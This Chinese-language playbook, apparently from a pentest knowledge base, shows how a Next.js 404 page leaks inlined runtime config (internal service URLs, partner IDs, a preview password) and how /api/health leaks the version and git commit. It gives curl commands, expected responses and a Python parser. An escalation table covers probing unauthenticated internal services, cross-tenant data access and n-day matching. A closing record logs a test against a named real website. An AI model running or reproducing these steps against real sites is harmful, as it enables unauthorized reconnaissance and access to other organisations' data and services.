# Next.js 404 页内联 window.__RUNTIME_CONFIG__ + /api/health 版本泄露

## 一句话

Next.js 把服务端运行时配置内联进全局模板后，**任意不存在的路径（404 not-found 页）同样会输出这份配置**。
因此不需要凭据、不需要真实路由，一条随机路径就能拿到全部下游服务地址、租户/partnerId 清单、功能开关与
静态口令；同栈的 `/api/health` 还匿名回显版本 + git commit，可用于精确匹配源码与 nday。

## 前置条件

- 目标 443 可达，**零 Cookie / 零 Authorization / 零账号**。
- 目标为 Next.js（或同类 SSR 框架，配置块以 `window.__RUNTIME_CONFIG__` / `window.__ENV__` /
  `window._env_` 形式内联）。
- 本机有 TUN / fake-IP / 全局代理时，curl 必须 `--noproxy '*'`（requests 用 `trust_env=False`），
  证书异常加 `-k`；DNS 被污染时用 `--resolve <host>:443:<真实 A>` 钉住。

## 复现步骤

### 1. 一发定生死：打必然 404 的随机路径

```bash
curl.exe -sk --noproxy '*' -D hdr.txt -o body.html \
  'https://<WWW_HOST>/api/zz-none-52395a1'
```

期望：

```
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=utf-8
Content-Length: 13359
...
<script>window.__RUNTIME_CONFIG__={"environment":"production",
  "graphqlApi":{"url":"https://graphql-api.services.<WWW_HOST>/graphql"},
  "orchestrationService":{
     "url":"https://orchestration-service.services.<WWW_HOST>",
     "internalUrl":"http://orchestration-service.default"},
  "videoApi":{"url":"http://video-api"},
  "previewGate":{"enabled":false,"password":"<REDACTED>"}
  ...};</script>
```

要点：

- 随机路径带一个无关前缀（`/api/`、`/_x/` 均可），避免撞真实路由被业务逻辑接管；
- 404 页由全局模板渲染，换任意路径结果相同，打一次即可；
- 长度在 10–20KB 量级属于正常（整页含内联 chunk 引用）。

### 2. 取健康检查：版本与 git commit

```bash
curl.exe -sk --noproxy '*' -D - 'https://<WWW_HOST>/api/health'
```

期望：

```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 124
{"status":"ok","version":"2.1.0","gitSha":"e636858da58f99c5012f00f5192bad57e971f4db",
 "timestamp":"2026-11-07T04:42:25.648Z"}
```

同类落点一并试：`/api/version`、`/healthz`、`/api/status`、`/api/config`、`/config.json`。

### 3. 本地解析配置（不要肉眼比对）

```python
import re, json
h = open('body.html', encoding='utf-8', errors='replace').read()
m = re.search(r'window\.__RUNTIME_CONFIG__\s*=\s*(\{.*?\})\s*;?\s*</script>', h, re.S)
cfg = json.loads(m.group(1))
print(json.dumps(cfg, indent=2, ensure_ascii=False))
```

注意非贪婪 `.*?` 到第一个 `</script>`：配置块后面往往紧跟大段 chunk 引用，贪婪会吞掉整页。

## 判据（三条同时满足才算成立）

1. `HTTP/1.1 404` 且 `Content-Type: text/html`（走的是框架错误页，不是 WAF/代理拦截页）；
2. body 中出现 `window.__RUNTIME_CONFIG__=` 赋值；
3. 内容包含**可用的**敏感字段：内部/容器内服务地址（如 `http://orchestration-service.default`）、
   partnerId/租户清单、功能开关口令、密钥类常量中至少一类。

> 只泄露 `environment`、`buildNumber` 这类无价值字段，不计。

## 升级利用（本条真正的价值）

| 泄露字段 | 后续动作 |
|---|---|
| `*.url` / `*.endpoint` | 直接换域名打；`internalUrl` 形如 `http://<svc>.<ns>` / `http://<svc>` 说明是 k8s/Compose 内部 DNS，同域通常挂着无鉴权服务（Socket.IO、gRPC-Web、内部 REST），按服务默认路径逐个探 |
| `partnerId` / `defaultPartnerId` / 租户清单 | 多租户站点可用于越权取数、拼 Socket.IO room、拼公开页 URL（公开 sitemap + 业务 id + partnerId 组合即可拉成员/详情） |
| `previewGate` / `featureFlag` / `enable*` + `password` | `enabled:true` 时该口令往往是 preview/staging 通道的静态口令，去首页引用的前端代码里定位它对应的 header / Cookie 名；`enabled:false` 记为潜在凭据，跟踪开关翻转 |
| `version` + `gitSha` | gitSha 去 GitHub 搜同名仓库/镜像；或按 version 拉上游 release 与 CHANGELOG，做「目标版本之后修了哪些安全洞」的差分，再逐条验可达性 |
| `environment:"production"` 与 internalUrl 同现 | 说明配置未按环境裁剪，同团队其他前端子域（embed / lobby / admin）大概率同一模板，横向复测同一条路径 |

## 失败常见原因

- **拿到的是代理拦截页**：本机有 TUN/fake-IP/全局代理而未加 `--noproxy '*'`（requests 未设
  `trust_env=False`）。表现为 200/502 且 body 是 HTML 错误页、不含目标域名特征。
- **打了真实静态资源**（`/favicon.ico`、`/robots.txt`）：可能 200 但不走 404 模板，换随机路径。
- **CDN 自定义错误响应**：CDN 把 404 body 改写成自己的页面，此时改打首页或真实业务页，
  配置块通常同样存在（首页被缓存成去配置版本时，404 反而是回源渲染的完整版，两个都要打）。
- **配置被拆成单独请求**：页面源码里找 `/_next/data/`、`*.json` 的实际 URL 直接取。
- **只看了首页就下「无泄露」结论**：首页与 404 页渲染路径可能不同，必须两处都验。

## 本次实测记录（task#32 / finding 1384）

- 目标：`https://www.getsetup.io`（198.18.95.2，CloudFront SIN2 前置）
- 时间：2026-11-07 04:31–04:42 (+08)，Windows 执行机 `curl.exe -k` 经平台出口
- 证据 1：`GET /api/zz-none-52395a1` → 404 / text/html / 13359B，内联 `__RUNTIME_CONFIG__`
  含 `graphql-api.services.www.getsetup.io/graphql`、
  `orchestration-service.services.www.getsetup.io` + `internalUrl: http://orchestration-service.default`、
  `video-api: http://video-api`、全部 partnerId 清单、`previewGate{enabled:false, password:<REDACTED>}`
- 证据 2：`GET /api/health` → 200 / application/json / 124B，
  `{"status":"ok","version":"2.1.0","gitSha":"e636858d…"}`
- 全程零 Cookie / 零 Authorization / 零账号。